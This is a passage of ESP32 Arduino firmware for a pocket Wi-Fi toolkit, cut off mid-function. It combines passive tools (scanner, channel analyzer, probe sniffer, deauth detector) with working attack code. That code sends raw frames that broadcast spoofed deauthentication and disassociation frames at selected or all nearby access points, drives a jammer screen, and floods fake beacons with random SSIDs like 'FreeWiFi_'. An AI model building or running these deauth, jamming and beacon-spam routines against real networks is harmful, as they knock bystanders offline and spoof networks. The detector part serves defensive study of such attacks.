/*
  wifi_tools.ino
  ============================================================================
  All 10 Wi-Fi tools (raw ESP32 Wi-Fi API only):
    1 AP Scanner        2 Channel Analyzer   3 RSSI Radar
    4 Hidden SSID       5 Probe Sniffer      6 Packet Monitor
    7 Deauth Detector   8 Deauth attack      9 Jammer      10 Beacon Spam
  Beacon Spam includes the "Infinite Random SSIDs" sub-mode.
  ============================================================================
*/

// ---------------------------------------------------------------------------
// Sniffer shared buffer (filled from the Wi-Fi callback)
// ---------------------------------------------------------------------------
void sniffClear() {
  portENTER_CRITICAL(&sniffMux);
  sniffCount = 0;
  memset(sniffList, 0, sizeof(sniffList));
  portEXIT_CRITICAL(&sniffMux);
}

uint8_t sniffCopy(SniffEntry* dst, uint8_t maxCount) {
  portENTER_CRITICAL(&sniffMux);
  uint8_t n = sniffCount;
  if (n > maxCount) n = maxCount;
  if (n > 0) memcpy(dst, sniffList, (size_t)n * sizeof(SniffEntry));
  portEXIT_CRITICAL(&sniffMux);
  return n;
}

void sniffAdd(const uint8_t* mac, const char* text, int8_t rssi,
              uint8_t channel) {
  portENTER_CRITICAL(&sniffMux);

  for (uint8_t i = 0; i < sniffCount; i++) {
    if (memcmp(sniffList[i].mac, mac, 6) == 0 &&
        strncmp(sniffList[i].text, text, sizeof(sniffList[i].text)) == 0) {
      sniffList[i].rssi = rssi;
      sniffList[i].channel = channel;
      portEXIT_CRITICAL(&sniffMux);
      return;
    }
  }

  uint8_t slot;
  if (sniffCount < SNIFF_MAX) {
    slot = sniffCount++;
  } else {
    for (uint8_t i = 0; i + 1 < SNIFF_MAX; i++) sniffList[i] = sniffList[i + 1];
    slot = SNIFF_MAX - 1;
  }

  memcpy(sniffList[slot].mac, mac, 6);
  strncpy(sniffList[slot].text, text, sizeof(sniffList[slot].text) - 1);
  sniffList[slot].text[sizeof(sniffList[slot].text) - 1] = '\0';
  sniffList[slot].rssi = rssi;
  sniffList[slot].channel = channel;

  portEXIT_CRITICAL(&sniffMux);
}

void copyLastDeauth(uint8_t* mac, uint8_t* channel, uint8_t* reason) {
  portENTER_CRITICAL(&sniffMux);
  memcpy(mac, lastDeauthBssid, 6);
  *channel = lastDeauthChannel;
  *reason = lastDeauthReason;
  portEXIT_CRITICAL(&sniffMux);
}

// ---------------------------------------------------------------------------
// Promiscuous-mode callback (runs in the Wi-Fi task; keep it short)
// ---------------------------------------------------------------------------
void wifiSnifferCb(void* buf, wifi_promiscuous_pkt_type_t type) {
  (void)type;
  if (buf == nullptr) return;

  const wifi_promiscuous_pkt_t* pkt = (const wifi_promiscuous_pkt_t*)buf;
  uint16_t len = (uint16_t)pkt->rx_ctrl.sig_len;
  if (len < 2) return;

  const uint8_t* p = pkt->payload;
  uint8_t fc0 = p[0];
  uint8_t ftype = (uint8_t)((fc0 >> 2) & 0x03);
  uint8_t subtype = (uint8_t)((fc0 >> 4) & 0x0F);
  int8_t rssi = (int8_t)pkt->rx_ctrl.rssi;
  uint8_t channel = (uint8_t)pkt->rx_ctrl.channel;
  uint8_t kind = sniffKind;

  // Packet monitor: count every frame, including short Control frames.
  if (kind == SNIFF_PACKET) {
    if (ftype == 0) cntMgmt++;
    else if (ftype == 1) cntCtrl++;
    else if (ftype == 2) cntData++;
    return;
  }

  if (len < 24) return;

  // --- Hidden SSID Finder -------------------------------------------------
  if (kind == SNIFF_HIDDEN) {
    if (ftype != 0 || (subtype != 0x08 && subtype != 0x05)) return;

    int off = 36;
    bool sawSsid = false;
    bool hidden = false;

    while (off + 2 <= (int)len) {
      uint8_t id = p[off];
      uint8_t l = p[off + 1];
      if (off + 2 + (int)l > (int)len) break;
      if (id == 0) {
        sawSsid = true;
        hidden = (l == 0);
        break;
      }
      off += 2 + (int)l;
    }
    if (!sawSsid) hidden = true;      // no SSID IE -> also hidden
    if (hidden) sniffAdd(p + 16, "", rssi, channel);
    return;
  }

  // --- Probe Sniffer ------------------------------------------------------
  if (kind == SNIFF_PROBE) {
    if (ftype != 0 || subtype != 0x04) return;

    int off = 24;
    while (off + 2 <= (int)len) {
      uint8_t id = p[off];
      uint8_t l = p[off + 1];
      if (off + 2 + (int)l > (int)len) break;
      if (id == 0 && l > 0) {
        char ssid[24];
        uint8_t n = l;
        if (n > sizeof(ssid) - 1) n = sizeof(ssid) - 1;
        memcpy(ssid, p + off + 2, n);
        ssid[n] = '\0';
        String shown = translitUtf8ToAscii(String(ssid));
        copyText(ssid, sizeof(ssid), shown.c_str());
        sanitizeText(ssid);
        sniffAdd(p + 10, ssid, rssi, channel);   // addr2 = client MAC
        break;
      }
      off += 2 + (int)l;
    }
    return;
  }

  // --- Deauth / Disassoc Detector ----------------------------------------
  if (kind == SNIFF_DEAUTH) {
    if (ftype != 0) return;
    if (subtype == 0x0C) cntDeauth++;
    else if (subtype == 0x0A) cntDisassoc++;
    else return;

    portENTER_CRITICAL(&sniffMux);
    memcpy(lastDeauthBssid, p + 16, 6);
    lastDeauthChannel = channel;
    lastDeauthReason = (len >= 26) ? p[24] : 0;
    portEXIT_CRITICAL(&sniffMux);
    deauthAlarm = 1;
    return;
  }

  // --- WiFi Clients -------------------------------------------------------
  if (kind == SNIFF_CLIENTS) {
    clientsRssiNow = rssi;
    clientsSniffFrame(p, (int)len, ftype, subtype);
    return;
  }

  // --- RSSI Radar ---------------------------------------------------------
  if (kind == SNIFF_RADAR) {
    if (ftype == 0 && memcmp(p + 16, radarBssid, 6) == 0) {
      radarRssi = rssi;
      radarFrames++;
    }
    return;
  }
}

// ---------------------------------------------------------------------------
// Wi-Fi / BLE / WebServer power management
// ---------------------------------------------------------------------------
bool wifiStart() {
  if (wtWifiOn) return true;

  WiFi.persistent(false);
  if (!WiFi.mode(WIFI_STA)) {
    Serial.println("WiFi: STA start failed");
    return false;
  }
  WiFi.setSleep(false);            // sleep breaks promiscuous mode
  WiFi.disconnect();
  wtWifiOn = true;
  delay(30);
  return true;
}

void wifiCancelScan() {
  if (scanRunning) {
    esp_wifi_scan_stop();
    scanRunning = false;
  }
  WiFi.scanDelete();
}

void wirelessRadioOff() {
  bool wasOn = (sniffKind != SNIFF_NONE) || scanRunning || wtWifiOn ||
               webServerStarted || bleReady || bleAdvActive || bleScanActive;

  esp_wifi_set_promiscuous(false);
  esp_wifi_set_promiscuous_rx_cb(NULL);
  sniffKind = SNIFF_NONE;

  wifiCancelScan();
  wtAutoFast = false;
  wtScanNextMs = 0;

  if (webServerStarted) {
    webServer.stop();
    webServerStarted = false;
  }

  bleShutdown();

  if (wtWifiOn) {
    WiFi.disconnect(true);
    WiFi.mode(WIFI_OFF);
    wtWifiOn = false;
    delay(30);
  }

  if (wasOn) Serial.println("Wireless radio: OFF");
}

// ---------------------------------------------------------------------------
// AP scanning
// ---------------------------------------------------------------------------
void sortApList() {
  for (uint8_t i = 1; i < apCount; i++) {
    ApInfo tmp = apList[i];
    int j = (int)i - 1;
    while (j >= 0 && apList[j].rssi < tmp.rssi) {
      apList[j + 1] = apList[j];
      j--;
    }
    apList[j + 1] = tmp;
  }
}

void buildChannelScores() {
  for (uint8_t c = 0; c <= 13; c++) channelScore[c] = 0;

  for (uint8_t i = 0; i < apCount; i++) {
    uint8_t ch = apList[i].channel;
    if (ch < 1 || ch > 13) continue;
    int8_t r = apList[i].rssi;
    uint16_t weight = 1;
    if (r > -90) weight += (uint16_t)((r + 90) / 5);
    channelScore[ch] += weight;
  }

  uint16_t best = 0xFFFF;
  bestChannel = 1;
  for (uint8_t c = 1; c <= 13; c++) {
    if (channelScore[c] < best) {
      best = channelScore[c];
      bestChannel = c;
    }
  }
}

void wifiStartScan() {
  if (!wifiStart()) return;

  esp_wifi_set_promiscuous(false);
  sniffKind = SNIFF_NONE;

  wifiCancelScan();
  scanDoneMs = 0;
  int16_t result = WiFi.scanNetworks(true, true, false, 150);
  if (result == WIFI_SCAN_RUNNING) {
    scanRunning = true;
    scanStartMs = millis();
#ifdef WT_RAW_SELFTEST
    Serial.printf("SCAN start: async=%d auto=%d t=%lu\n", 1,
                  (int)wtAutoFast, (unsigned long)scanStartMs);
#endif
  } else {
    scanRunning = false;
  }
}

bool wifiPollScan() {
  if (!scanRunning) return false;

  int16_t result = WiFi.scanComplete();
  // WiFiScan's own async timeout can fire before the driver delivers the
  // scan-done callback. Keep waiting for the result instead of throwing the
  // scan away; only a real overall timeout stops and restarts the radio scan.
  if (result == WIFI_SCAN_RUNNING || result == WIFI_SCAN_FAILED) {
    if ((uint32_t)(millis() - scanStartMs) > 12000) {
#ifdef WT_RAW_SELFTEST
      Serial.printf("SCAN fail timeout ms=%lu\n",
                    (unsigned long)(millis() - scanStartMs));
#endif
      esp_wifi_scan_stop();
      WiFi.scanDelete();
      scanRunning = false;
      scanDoneMs = millis();
    }
    return false;
  }

  apCount = 0;
  int n = (int)result;
  if (n > (int)AP_MAX) n = (int)AP_MAX;

  for (int i = 0; i < n; i++) {
    uint8_t* bssid = WiFi.BSSID(i);
    if (bssid == nullptr) continue;

    String ssid = translitUtf8ToAscii(WiFi.SSID(i));
    ApInfo& ap = apList[apCount];
    memset(&ap, 0, sizeof(ap));

    copyText(ap.ssid, sizeof(ap.ssid), ssid.c_str());
    sanitizeText(ap.ssid);

    memcpy(ap.bssid, bssid, 6);
    ap.rssi = (int8_t)WiFi.RSSI(i);
    ap.channel = (uint8_t)WiFi.channel(i);
    ap.auth = (uint8_t)WiFi.encryptionType(i);
    ap.hidden = (ssid.length() == 0) ? 1 : 0;
    if (!chanMaskHas(ap.channel)) continue;   // scan on checked channels only
    apCount++;
  }

  WiFi.scanDelete();
  scanRunning = false;
  scanDoneMs = millis();

  sortApList();
  buildChannelScores();
#ifdef WT_RAW_SELFTEST
  Serial.printf("SCAN done: n=%d ap=%u ms=%lu\n", (int)result,
                (unsigned)apCount, (unsigned long)(millis() - scanStartMs));
#endif

  if (apCount == 0) wtSel = 0;
  else if (wtSel >= apCount) wtSel = apCount - 1;
  return true;
}

// Auto Fast mode: keep an async scan running, poll it at a fixed 200 ms
// (5 Hz) cadence and immediately start the next scan after applying results.
void serviceAutoFastScan() {
  if (!wtAutoFast) return;

  uint32_t now = millis();
  if (wtScanNextMs != 0 &&
      (uint32_t)(now - wtScanNextMs) < 200u) return;
  wtScanNextMs = now;
  wtAutoPollTicks++;

  if (scanRunning) {
    if (wifiPollScan()) uiDirty = true;
  }
  if (!scanRunning) {
    wifiStartScan();
    if (scanRunning) wtAutoScanStarts++;
  }
}

// ---------------------------------------------------------------------------
// Scan-mode chooser (before every AP-scanning Wi-Fi tool except Deauth Attack)
// ---------------------------------------------------------------------------
bool wtToolHasScanChooser(uint8_t tool) {
  return tool == WT_AP_SCAN || tool == WT_CHANNEL_ANALYZER ||
         tool == WT_RSSI_RADAR || tool == WT_WIFI_CLIENTS;
}

void drawScanModeScreen() {
  beginFrame();
  drawHeader("SCAN MODE");
  drawRow(11, "1. Classic (Rescan)", wtScanChoice == 0);
  drawRow(20, "2. Auto Fast (5 Hz)", wtScanChoice == 1);
  display.setCursor(0, 34);
  display.print("Auto: async scan / 200ms");
  printFooter("A/B #run  *exit");
}

void wtApplyScanModeChoice() {
  uint8_t tool = wtTool;
  wtAutoFast = (wtScanChoice == 1);
  wtScanSetup = false;
  wtPhase = 0;
  wtAutoPollTicks = 0;
  wtAutoScanStarts = 0;
  wtScanNextMs = 0;

#ifdef WT_RAW_SELFTEST
  Serial.printf("SCAN MODE: tool=%u choice=%s auto=%d\n", (unsigned)tool,
                wtScanChoice ? "Auto Fast (5 Hz)" : "Classic (Rescan)",
                (int)wtAutoFast);
#endif

  if (tool == WT_CHANNEL_ANALYZER) {
    wtChanPurpose = 0;
    wtChanCursor = 0;
    // Channel selection stays phase 0; scanning begins after '# run'.
  } else if (tool == WT_AP_SCAN || tool == WT_RSSI_RADAR ||
             tool == WT_WIFI_CLIENTS) {
    wifiStartScan();
  }
  uiDirty = true;
}

void handleScanModeKey(char key) {
  if (key == 'A') {
    wtScanChoice = 0;
    uiDirty = true;
  } else if (key == 'B') {
    wtScanChoice = 1;
    uiDirty = true;
  } else if (key == '1') {
    wtScanChoice = 0;
    wtApplyScanModeChoice();
  } else if (key == '2') {
    wtScanChoice = 1;
    wtApplyScanModeChoice();
  } else if (key == '#') {
    wtApplyScanModeChoice();
  }
}

// ---------------------------------------------------------------------------
// Channels / promiscuous mode
// ---------------------------------------------------------------------------
bool wifiSetChannel(uint8_t channel) {
  if (channel < 1) channel = 1;
  if (channel > 13) channel = 13;
  return (esp_wifi_set_channel(channel, WIFI_SECOND_CHAN_NONE) == ESP_OK);
}

void wifiHopChannel() {
  static uint8_t hop = 1;
  hop = (hop >= 13) ? 1 : (uint8_t)(hop + 1);
  wifiSetChannel(hop);
}

constexpr uint32_t PROMIS_TRAFFIC =
    WIFI_PROMIS_FILTER_MASK_MGMT |
    WIFI_PROMIS_FILTER_MASK_DATA |
    WIFI_PROMIS_FILTER_MASK_CTRL |
    WIFI_PROMIS_CTRL_FILTER_MASK_ALL;

bool wifiStartSniff(uint8_t kind, uint32_t filterMask) {
  if (!wifiStart()) return false;

  esp_wifi_set_promiscuous(false);
  wifiCancelScan();
  sniffKind = SNIFF_NONE;

  wifi_promiscuous_filter_t filter;
  filter.filter_mask = filterMask;
  esp_wifi_set_promiscuous_filter(&filter);

  sniffKind = kind;
  if (esp_wifi_set_promiscuous_rx_cb(&wifiSnifferCb) != ESP_OK) {
    sniffKind = SNIFF_NONE;
    return false;
  }
  if (esp_wifi_set_promiscuous(true) != ESP_OK) {
    sniffKind = SNIFF_NONE;
    return false;
  }
  return true;
}

// ---------------------------------------------------------------------------
// Raw 802.11 frame builders
// ---------------------------------------------------------------------------
uint8_t wtFrame[128];

int buildBeaconFrame(const char* ssid, const uint8_t* bssid, uint8_t channel) {
  uint8_t* f = wtFrame;
  memset(f, 0, 64);

  f[0] = 0x80;                     // Beacon
  f[1] = 0x00;
  f[2] = 0x00;
  f[3] = 0x00;
  memset(f + 4, 0xFF, 6);          // broadcast destination
  memcpy(f + 10, bssid, 6);        // source
  memcpy(f + 16, bssid, 6);        // BSSID
  f[22] = 0x00;
  f[23] = 0x00;

  f[32] = 0x64;                    // beacon interval 100 TU
  f[33] = 0x00;
  f[34] = 0x01;                    // capability: ESS
  f[35] = 0x04;

  int i = 36;
  uint8_t ssidLen = (uint8_t)strlen(ssid);
  if (ssidLen > 32) ssidLen = 32;
  f[i++] = 0x00;                   // SSID IE
  f[i++] = ssidLen;
  memcpy(f + i, ssid, ssidLen);
  i += ssidLen;

  f[i++] = 0x01;                   // supported rates
  f[i++] = 0x04;
  f[i++] = 0x82;
  f[i++] = 0x84;
  f[i++] = 0x8B;
  f[i++] = 0x96;

  f[i++] = 0x03;                   // DS parameter: channel
  f[i++] = 0x01;
  f[i++] = channel;
  return i;
}

esp_err_t sendRawFrame(const uint8_t* frame, int len) {
  if (len < 24 || len > 1500) return ESP_ERR_INVALID_ARG;
  return esp_wifi_80211_tx(WIFI_IF_STA, frame, len, false);
}

int buildMgmtBroadcast(uint8_t* f, const uint8_t* bssid, uint8_t fc0,
                       uint16_t reason) {
  memset(f, 0, 26);
  f[0] = fc0;
  f[1] = 0x00;
  f[2] = 0x00;
  f[3] = 0x00;
  memset(f + 4, 0xFF, 6);
  memcpy(f + 10, bssid, 6);
  memcpy(f + 16, bssid, 6);
  f[22] = (uint8_t)wtRandom();
  f[23] = (uint8_t)(wtRandom() >> 3);
  f[24] = (uint8_t)(reason & 0xFF);
  f[25] = (uint8_t)(reason >> 8);
  return 26;
}

void sendAttackFrame(const uint8_t* bssid, uint8_t channel, uint8_t fc0) {
  wifiSetChannel(channel);
  uint8_t f[26];
  uint16_t reason = (uint16_t)(1 + (wtRandom() % 6));
  int len = buildMgmtBroadcast(f, bssid, fc0, reason);
  if (sendRawFrame(f, len) == ESP_OK) atkSent++;
  else atkErrors++;
}

void sendDeauthFrame(const uint8_t* bssid, uint8_t channel) {
  sendAttackFrame(bssid, channel, 0xC0);
}

void sendDisassocFrame(const uint8_t* bssid, uint8_t channel) {
  sendAttackFrame(bssid, channel, 0xA0);
}

// ---------------------------------------------------------------------------
// Random SSID generator for Beacon Spam "Infinite Random SSIDs"
// ---------------------------------------------------------------------------
void makeRandomSsid(char* out, size_t size) {
  static const char* const PREFIX[] = {
    "FreeWiFi_", "Home_", "Cafe_", "IoT_", "Guest_", "NET_",
    "Linksys_", "TP-Link_", "AndroidAP_", "iPhone_", "Mall_", "Metro_"
  };
  constexpr uint8_t PREFIX_COUNT =
      (uint8_t)(sizeof(PREFIX) / sizeof(PREFIX[0]));
  const char* pre = PREFIX[wtRandom() % PREFIX_COUNT];
  snprintf(out, size, "%s%04X%02X", pre,
           (unsigned)(wtRandom() & 0xFFFF), (unsigned)(wtRandom() & 0xFF));
}

void beaconSpamBuildFinite() {
  bsActive = BS_OPTIONS[bsOpt];
  if (bsActive > BS_MAX) bsActive = BS_MAX;
  for (uint8_t i = 0; i < bsActive; i++) {
    snprintf(bsSsid[i], sizeof(bsSsid[i]), "%s_%02u",
             BS_NAMES[i % BS_NAME_COUNT], (unsigned)(i + 1));
    randomMac(bsMac[i]);
  }
  bsIndex = 0;
}

// ---------------------------------------------------------------------------
// Drawing: WiFi menu and tools
// ---------------------------------------------------------------------------
void drawApLine(int16_t y, uint8_t index, bool selected) {
  char ssid[13];
  if (apList[index].ssid[0] != '\0') {
    strncpy(ssid, apList[index].ssid, 12);
    ssid[12] = '\0';
  } else {
    strcpy(ssid, "<hidden>");
  }

  char line[40];
  snprintf(line, sizeof(line), "%-12s%2u%4d %s",
           ssid, (unsigned)apList[index].channel, (int)apList[index].rssi,
           authShort(apList[index].auth));
  drawRow(y, line, selected);
}

void drawWifiMenuScreen() {
  beginFrame();

  char title[24];
  snprintf(title, sizeof(title), "WiFi %u/%u", (unsigned)(wtMenuIndex + 1),
           (unsigned)WT_WIFI_COUNT);
  drawHeader(title);

  listWindow(WT_WIFI_COUNT, wtMenuIndex, WT_MENU_ROWS, &wtMenuTop);

  for (uint8_t r = 0; r < WT_MENU_ROWS; r++) {
    uint8_t index = (uint8_t)(wtMenuTop + r);
    if (index >= WT_WIFI_COUNT) break;

    char line[32];
    snprintf(line, sizeof(line), "%u %s", (unsigned)(index + 1),
             wtName(index));
    drawRow(11 + (int16_t)r * 9, line, index == wtMenuIndex);
  }

  printFooter("A/B #run *out 1-9");
}

void drawApScanScreen() {
  beginFrame();

  char title[24];
  if (scanRunning) snprintf(title, sizeof(title), "%s", "AP SCAN ...");
  else snprintf(title, sizeof(title), "AP SCAN %u",
                (unsigned)apCount);
  drawHeader(title);

  if (apCount == 0) {
    display.setCursor(0, 20);
    display.print(scanRunning ? "Scanning..."
                              : "No networks");
    display.setCursor(0, 34);
    display.print(scanRunning ? "Please wait"
                              : "Press # to rescan");
    printFooter("* exit");
    return;
  }

  listWindow(apCount, wtSel, 5, &wtTop);
  for (uint8_t r = 0; r < 5; r++) {
    uint8_t index = (uint8_t)(wtTop + r);
    if (index >= apCount) break;
    drawApLine(11 + (int16_t)r * 9, index, index == wtSel);
  }
  printFooter("A/B  #rescan  *exit");
}

void drawChannelAnalyzerScreen() {
  beginFrame();

  char title[24];
  if (scanRunning) snprintf(title, sizeof(title), "%s", "CHANNELS ...");
  else snprintf(title, sizeof(title), "CHANNELS best:%u",
                (unsigned)bestChannel);
  drawHeader(title);

  if (apCount == 0) {
    display.setCursor(0, 20);
    display.print(scanRunning ? "Analyzing..."
                              : "No networks");
    display.setCursor(0, 34);
    display.print(scanRunning ? "Please wait"
                              : "Press # to rescan");
    printFooter("* exit");
    return;
  }

  uint16_t maxScore = 1;
  for (uint8_t c = 1; c <= 13; c++) {
    if (channelScore[c] > maxScore) maxScore = channelScore[c];
  }

  const int16_t baseY = 46, topY = 13;
  for (uint8_t c = 1; c <= 13; c++) {
    int16_t x = 3 + (int16_t)(c - 1) * 9;
    int16_t h = (int16_t)(((uint32_t)channelScore[c] *
                           (uint32_t)(baseY - topY)) / maxScore);
    if (channelScore[c] > 0 && h < 1) h = 1;
    if (h > 0) display.fillRect(x, baseY - h, 8, h, SSD1306_WHITE);
    display.drawPixel(x + 3, baseY + 1, SSD1306_WHITE);
  }

  for (uint8_t c = 1; c <= 13; c += 3) {
    char label[3];
    snprintf(label, sizeof(label), "%u", (unsigned)c);
    display.setCursor(3 + (int16_t)(c - 1) * 9, 48);
    display.print(label);
  }

  char footer[28];
  snprintf(footer, sizeof(footer), "Best %u  #scan  *exit",
           (unsigned)bestChannel);
  printFooter(footer);
}

// ---------------------------------------------------------------------------
// RSSI Radar: top line shows the tracked SSID, then RSSI + bar
// ---------------------------------------------------------------------------
void drawRadarScreen() {
  beginFrame();

  if (wtPhase == 0) {
    drawHeader("RADAR: pick AP");

    if (apCount == 0) {
      display.setCursor(0, 20);
      display.print(scanRunning ? "Scanning..."
                                : "No networks");
      display.setCursor(0, 34);
      display.print(scanRunning ? "Please wait"
                                : "Press # to rescan");
      printFooter("* exit");
      return;
    }

    listWindow(apCount, wtSel, 5, &wtTop);
    for (uint8_t r = 0; r < 5; r++) {
      uint8_t index = (uint8_t)(wtTop + r);
      if (index >= apCount) break;
      drawApLine(11 + (int16_t)r * 9, index, index == wtSel);
    }
    printFooter("A/B  #start  *exit");
    return;
  }

  // Top line: name (SSID) of the tracked network.
  char title[24];
  if (radarSsid[0] != '\0') {
    strncpy(title, radarSsid, 21);
    title[21] = '\0';
  } else {
    strcpy(title, "<hidden>");
  }
  drawHeader(title);

  char big[12];
  if (radarRssi <= -127) strcpy(big, "--");
  else snprintf(big, sizeof(big), "%d", (int)radarRssi);
  printCentered(big, 11, 3);

  const int16_t barX = 8, barY = 37, barW = 112, barH = 8;
  display.drawRect(barX, barY, barW, barH, SSD1306_WHITE);
  if (radarRssi > -127) {
    int16_t level = (int16_t)map((int)radarRssi, -100, -30, 0, barW - 4);
    level = constrain(level, 0, barW - 4);
    if (level > 0) display.fillRect(barX + 2, barY + 2, level, barH - 4,
                                    SSD1306_WHITE);
  }

  char line[24];
  if (radarMin <= -127 || radarMax <= -127) {
    strcpy(line, "Min --  Max --");
  } else {
    snprintf(line, sizeof(line), "Min %d  Max %d", (int)radarMin,
             (int)radarMax);
  }
  display.setCursor(0, 47);
  display.print(line);

  printFooter("A/B ap #list *exit");
}

void drawHiddenScreen() {
  beginFrame();

  char title[24];
  snprintf(title, sizeof(title), "HIDDEN %u", (unsigned)sniffCount);
  drawHeader(title);

  SniffEntry entries[SNIFF_MAX];
  uint8_t n = sniffCopy(entries, SNIFF_MAX);

  if (n == 0) {
    display.setCursor(0, 20); display.print("Listening...");
    display.setCursor(0, 34); display.print("Hidden AP beacons");
    printFooter("A/B #clr *exit");
    return;
  }

  if (wtSel >= n) wtSel = (uint8_t)(n - 1);

  listWindow(n, wtSel, 5, &wtTop);
  for (uint8_t r = 0; r < 5; r++) {
    uint8_t index = (uint8_t)(wtTop + r);
    if (index >= n) break;

    char mac[16];
    macToText(entries[index].mac, mac, sizeof(mac), true);

    char line[28];
    snprintf(line, sizeof(line), "%s %2u %4d", mac,
             (unsigned)entries[index].channel, (int)entries[index].rssi);
    drawRow(11 + (int16_t)r * 9, line, index == wtSel);
  }
  printFooter("A/B  #clear  *exit");
}

void drawProbeScreen() {
  beginFrame();

  char title[24];
  snprintf(title, sizeof(title), "PROBES %u", (unsigned)sniffCount);
  drawHeader(title);

  SniffEntry entries[SNIFF_MAX];
  uint8_t n = sniffCopy(entries, SNIFF_MAX);

  if (n == 0) {
    display.setCursor(0, 20); display.print("Listening...");
    display.setCursor(0, 34); display.print("Probe requests");
    printFooter("A/B #clr *exit");
    return;
  }

  if (wtSel >= n) wtSel = (uint8_t)(n - 1);

  for (uint8_t r = 0; r < 2; r++) {
    uint8_t index = (uint8_t)(wtSel + r);
    if (index >= n) break;

    int16_t y = 11 + (int16_t)r * 18;
    char mac[20];
    macToText(entries[index].mac, mac, sizeof(mac), false);
    display.setCursor(0, y);
    display.print("MAC ");
    display.print(mac);

    char ssid[18];
    strncpy(ssid, entries[index].text, 16);
    ssid[16] = '\0';
    display.setCursor(0, y + 8);
    display.print("SSID ");
    display.print(ssid);
  }
  printFooter("A/B  #clear  *exit");
}

void drawPacketScreen() {
  beginFrame();

  char title[24];
  snprintf(title, sizeof(title), "PKT MON ch%u",
           (unsigned)pktChannel);
  drawHeader(title);

  char big[16];
  snprintf(big, sizeof(big), "%u pps", (unsigned)pktPps);
  printCentered(big, 12, 2);

  char line[20];
  snprintf(line, sizeof(line), "MGMT %u", (unsigned)ppsMgmt);
  display.setCursor(0, 29); display.print(line);
  snprintf(line, sizeof(line), "DATA %u", (unsigned)ppsData);
  display.setCursor(0, 38); display.print(line);
  snprintf(line, sizeof(line), "CTRL %u", (unsigned)ppsCtrl);
  display.setCursor(0, 47); display.print(line);

  printFooter("1< 2> #rst *exit");
}

void drawDeauthDetectorScreen() {
  beginFrame();
  drawHeader("DEAUTH DETECT");

  bool alert = (lastAlarmMs != 0) &&
               ((uint32_t)(millis() - lastAlarmMs) < 5000);

  if (alert) {
    display.fillRect(0, 11, SCREEN_WIDTH, 10, SSD1306_WHITE);
    display.setTextColor(SSD1306_BLACK);
    display.setCursor(4, 12);
    display.print("!! DEAUTH FLOOD !!");
    display.setTextColor(SSD1306_WHITE);
  } else {
    display.setCursor(0, 12);
    display.print("Monitoring...");
  }

  char line[28];
  snprintf(line, sizeof(line), "Deauth:   %lu",
           (unsigned long)cntDeauth);
  display.setCursor(0, 24); display.print(line);
  snprintf(line, sizeof(line), "Disassoc: %lu",
           (unsigned long)cntDisassoc);
  display.setCursor(0, 34); display.print(line);

  uint8_t mac[6];
  uint8_t channel = 0, reason = 0;
  copyLastDeauth(mac, &channel, &reason);

  char macText[16];
  macToText(mac, macText, sizeof(macText), true);
  snprintf(line, sizeof(line), "BSSID %s", macText);
  display.setCursor(0, 44); display.print(line);

  snprintf(line, sizeof(line), "ch%u r%u #rst *exit",
           (unsigned)channel, (unsigned)reason);
  printFooter(line);
}

void drawDeauthAttackScreen() {
  beginFrame();

  if (wtPhase == 0) {
    drawHeader("DEAUTH TARGET");

    uint8_t rows = (uint8_t)(apCount + 1);
    if (wtSel > apCount) wtSel = apCount;
    listWindow(rows, wtSel, 5, &wtTop);

    for (uint8_t r = 0; r < 5; r++) {
      uint8_t index = (uint8_t)(wtTop + r);
      if (index >= rows) break;

      char line[32];
      if (index == 0) {
        snprintf(line, sizeof(line), "[%c] ALL NETWORKS",
                 deauthAll ? 'x' : ' ');
      } else {
        uint8_t apIndex = (uint8_t)(index - 1);
        bool ticked = deauthAll ||
                      (deauthSelMask & (1u << apIndex)) != 0;
        char ssid[11];
        if (apList[apIndex].ssid[0] != '\0') {
          strncpy(ssid, apList[apIndex].ssid, 9);
          ssid[9] = '\0';
        } else {
          strcpy(ssid, "<hidden>");
        }
        snprintf(line, sizeof(line), "[%c]%.9s c%u %d",
                 ticked ? 'x' : ' ', ssid,
                 (unsigned)apList[apIndex].channel,
                 (int)apList[apIndex].rssi);
      }
      drawRow(11 + (int16_t)r * 9, line, index == wtSel);
    }
    printFooter("A/B C #run *exit");
    return;
  }

  drawHeader("DEAUTH ATTACK");

  uint8_t targets = 0;
  if (atkAll) targets = apCount;
  else {
    for (uint8_t i = 0; i < apCount; i++) {
      if (atkMask & (1u << i)) targets++;
    }
  }

  char line[32];
  snprintf(line, sizeof(line), "Targets: %u", (unsigned)targets);
  display.setCursor(0, 12); display.print(line);

  if (atkAll) {
    strcpy(line, "BSSID: all");
  } else {
    uint8_t only = 0, onlyCount = 0;
    for (uint8_t i = 0; i < apCount; i++) {
      if (atkMask & (1u << i)) { only = i; onlyCount++; }
    }
    if (onlyCount == 1) {
      char mac[16];
      macToText(apList[only].bssid, mac, sizeof(mac), true);
      snprintf(line, sizeof(line), "BSSID %s", mac);
    } else {
      strcpy(line, "BSSID: multi");
    }
  }
  display.setCursor(0, 22); display.print(line);

  snprintf(line, sizeof(line), "Sent:  %lu",
           (unsigned long)atkSent);
  display.setCursor(0, 33); display.print(line);

  if (atkSent == 0 && atkErrors >= 8) strcpy(line, "Err! no WT_RAW_TX");
  else snprintf(line, sizeof(line), "Error: %lu",
                (unsigned long)atkErrors);
  display.setCursor(0, 43); display.print(line);

  printFooter("# stop   * exit");
}

void drawJammerScreen() {
  beginFrame();

  if (wtPhase == 0) {
    drawHeader("JAMMER SETUP");

    listWindow(14, wtSel, 5, &wtTop);
    for (uint8_t r = 0; r < 5; r++) {
      uint8_t index = (uint8_t)(wtTop + r);
      if (index >= 14) break;

      char line[24];
      if (index == 0) strcpy(line, ">> ALL CHANNELS");
      else snprintf(line, sizeof(line), "CH %u", (unsigned)index);
      drawRow(11 + (int16_t)r * 9, line, index == wtSel);
    }
    printFooter("A/B  #start  *exit");
    return;
  }

  drawHeader("JAMMER RUN");

  char big[16];
  snprintf(big, sizeof(big), "%lu", (unsigned long)jamSent);
  printCentered(big, 12, 2);

  char line[28];
  snprintf(line, sizeof(line), "Frames  %u/s",
           (unsigned)jamFps);
  display.setCursor(0, 32); display.print(line);

  if (jamChoice == 0) {
    snprintf(line, sizeof(line), "Hop ch %u  Err %lu",
             (unsigned)jamChannel, (unsigned long)jamErrors);
  } else {
    snprintf(line, sizeof(line), "Ch %u  Err %lu",
             (unsigned)jamChoice, (unsigned long)jamErrors);
  }
  display.setCursor(0, 43); display.print(line);
  printFooter("# stop  *exit");
}

// ---------------------------------------------------------------------------
// Beacon Spam: fixed count or endless random SSIDs/MACs
// ---------------------------------------------------------------------------
void drawBeaconSpamScreen() {
  beginFrame();

  if (wtPhase == 0) {
    drawHeader("BEACON SPAM");

    for (uint8_t r = 0; r < BS_SEL_COUNT; r++) {
